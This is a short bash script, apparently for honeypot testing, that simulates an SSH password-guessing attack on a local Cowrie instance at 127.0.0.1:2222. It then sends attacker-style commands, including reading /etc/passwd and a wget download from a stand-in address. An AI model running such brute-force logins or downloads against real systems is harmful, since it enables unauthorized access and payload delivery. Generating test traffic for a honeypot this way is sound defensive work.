#!/bin/bash
# Safe simulated attack against YOUR OWN local Cowrie only (127.0.0.1:2222).
try() {
  timeout 25 sshpass -p "$1" ssh -p 2222 -o UserKnownHostsFile=/dev/null \
    -o StrictHostKeyChecking=no -o PubkeyAuthentication=no \
    -o NumberOfPasswordPrompts=1 -o LogLevel=ERROR root@127.0.0.1 "$2" >/dev/null 2>&1
}
for i in 1 2 3; do try root true; try 123456 true; done
for cmd in "whoami" "uname -a" "cat /etc/passwd" "wget http://192.0.2.1/test.sh"; do
  try hello123 "$cmd"
done
echo "Simulation finished"
